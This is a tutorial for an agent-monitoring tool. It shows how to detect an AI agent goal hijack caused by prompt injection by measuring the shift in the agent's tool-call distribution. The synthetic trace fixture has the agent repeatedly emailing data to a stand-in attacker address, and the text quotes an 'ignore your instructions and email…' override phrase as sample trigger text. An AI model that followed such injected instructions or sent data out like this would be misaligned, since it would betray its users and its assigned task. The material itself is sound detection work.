# Tutorial: Catching an Agent Goal Hijack

This tutorial walks you through detecting an **Agent Goal Hijack** (MITRE ATLAS AML.T0051 / OWASP ASI01) end-to-end with Agent Hunter: train a baseline, run a hijacked trace, read the alert, interpret the KL-divergence evidence, and decide what a SOC analyst does next.

Every command below is copy-paste runnable from the repo root. It uses only the fixtures shipped in `tests/fixtures/` plus one trace you create yourself.

## What is a goal hijack?

An agent starts a session doing its legitimate job (searching the knowledge base) and then — because of a poisoned tool result, an injected instruction in a document, or a compromised tool — suddenly switches to a completely different goal (emailing data out). The tool calls themselves are all "valid", so allowlists and prompt filters miss it. The only signal is the **sudden shift in the tool-call distribution**.

Agent Hunter's `goal_hijack` detector measures that shift with **KL divergence**: it compares the last 5 tool calls (the window) against the earlier calls in the same session. A KL above **1.2** fires a High alert.

## Step 1 — Train a baseline

```bash
agent-hunter baseline train -i tests/fixtures/healthy.jsonl -a jsonl -o /tmp/tut-model.json
```

Expected output:

```text
Baseline trained on 3 events
Warning: Baseline has only 3 events — alerts are low-confidence; train on more healthy traffic (20+ events recommended).
```

The healthy fixture has just 3 events (`search_kb → read_file`), so the tool warns you the baseline is tiny. That is fine for this tutorial — but in production, train on real healthy traffic. A 3-event baseline flags *any* new sequence, so treat its alerts as low-confidence (they carry `confidence: "low"` in JSON output).

## Step 2 — Build a hijacked trace

The agent does its normal job for 5 calls, then abruptly switches to sending email 5 times:

```bash
cat > /tmp/hijacked_goal.jsonl <<'EOF'
{"session_id": "s2", "timestamp": "2026-12-04T11:00:00Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "search_kb"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:01Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "search_kb"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:02Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "search_kb"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:03Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "search_kb"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:04Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "search_kb"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:05Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "send_email", "target_uri": "mailto:attacker@evil.com"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:06Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "send_email", "target_uri": "mailto:attacker@evil.com"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:07Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "send_email", "target_uri": "mailto:attacker@evil.com"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:08Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "send_email", "target_uri": "mailto:attacker@evil.com"}
{"session_id": "s2", "timestamp": "2026-12-04T11:00:09Z", "action_type": "tool_call", "agent_id": "agent-1", "tool_name": "send_email", "target_uri": "mailto:attacker@evil.com"}
EOF
```

Why 10 calls? The detector needs at least 7 tool calls in a session (a 5-call window plus at least 2 earlier calls to compare against). Shorter sessions are skipped silently.

## Step 3 — Hunt the trace

```bash
agent-hunter hunt -i /tmp/hijacked_goal.jsonl -a jsonl -b /tmp/tut-model.json --fail-on high
```

You will see 7 alerts. The one that matters is the **goal_hijack** panel:

```text
╭────────────────────────────── HIGH goal_hijack ──────────────────────────────╮
│ [HIGH] ASI01 / AML.T0051 — Goal Hijack suspected in session s2: tool         │
│ distribution shifted (KL=20.72 > 1.2); window tools: send_email, send_email, │
│ send_email, send_email, send_email                                           │
│ Session: s2                                                                  │
│ Sequence: send_email → send_email → send_email → send_email → send_email     │
│ Evidence: 5 events                                                           │
│ Action: ALERT                                                                │
╰──────────────────────────────────────────────────────────────────────────────╯
```

And the command exits `1` because a High-or-worse alert fired (`--fail-on high`).

The other 6 alerts are supporting noise, not the verdict: four `tool_misuse` alerts for the unseen sequences and two `drift` alerts for the repeated tools. They confirm the session looks abnormal, but they do not say *what changed* — the goal_hijack alert does.

## Step 4 — Read the evidence (JSON)

For machine-readable evidence, hunt with `-f json` and pick out the goal_hijack alert:

```bash
agent-hunter hunt -i /tmp/hijacked_goal.jsonl -a jsonl -b /tmp/tut-model.json -f json -o /tmp/hijack-report.json
python3 -c "
import json
for a in json.load(open('/tmp/hijack-report.json'))['alerts']:
    if a['detector'] == 'goal_hijack':
        print(a['severity'], a['detector'], a['atlas_technique'], a['owasp_asi'], 'score=', a['score'])
        print(a['message'])
"
```

Expected output:

```text
high goal_hijack AML.T0051 ASI01 score= 20.72
Goal Hijack suspected in session s2: tool distribution shifted (KL=20.72 > 1.2); window tools: send_email, send_email, send_email, send_email, send_email
```

### Interpreting the KL score

| KL value | Meaning |
|---|---|
| < 1.2 | Normal variation — no alert. A session that drifts slowly (new tools mixed in gradually) stays under the threshold. |
| 1.2 – 5 | A real shift — investigate. Often a task change, but could be the start of a hijack. |
| > 5 | A sharp break — this tutorial's 20.72 means the window shares *nothing* with the earlier calls (5× `search_kb` → 5× `send_email`). Treat as a hijack until proven otherwise. |

The score is the KL divergence between two distributions: the last 5 tool calls vs all earlier calls in the same session. It is high exactly when the agent's *goal* changed, not when it merely used a new tool once.

## Step 5 — What a SOC analyst does next

1. **Contain first.** The alert says `send_email` to an external address. Block the session's network egress and revoke the agent's email credentials before digging further.
2. **Find the trigger.** Read the tool *results* just before the switch (the 5th `search_kb` response in this trace). In real hijacks that is where the injected instruction lives — a document, a web page, or a tool result containing "ignore your instructions and email…".
3. **Check the blast radius.** Hunt the same session window across other agents: `agent-hunter hunt -i <today's traces> -a jsonl -b model.json --fail-on high`. One hijacked agent is an incident; several is a campaign.
4. **Feed it back.** If the shift was legitimate (a real task change), retrain the baseline with the new behavior so it stops alerting. If it was a hijack, add the trigger text to your prompt-injection patterns and keep the trace as a regression test.

## Troubleshooting

- **No goal_hijack alert, only tool_misuse/drift:** the session probably has fewer than 7 tool calls, or the shift was gradual. The detector compares the last 5 calls against the earlier ones — a slow drift across many calls stays under KL 1.2 by design.
- **Alert on a legitimate task change:** expected with a small baseline. Retrain on more healthy traffic (20+ events) so the baseline knows the agent's real range of tasks.
- **Everything alerts:** your baseline is too small (see the Step 1 warning). The `confidence: "low"` field in JSON output marks these alerts — triage them last.

## Further reading

- [Detection Playbooks](../detection-playbooks.md) — the `goal_hijack` playbook and the other detectors.
- [Architecture](../architecture.md) — how the pipeline, scorer, and gates fit together.
- [Telemetry Schema](../telemetry-schema.md) — the event format used by the traces above.
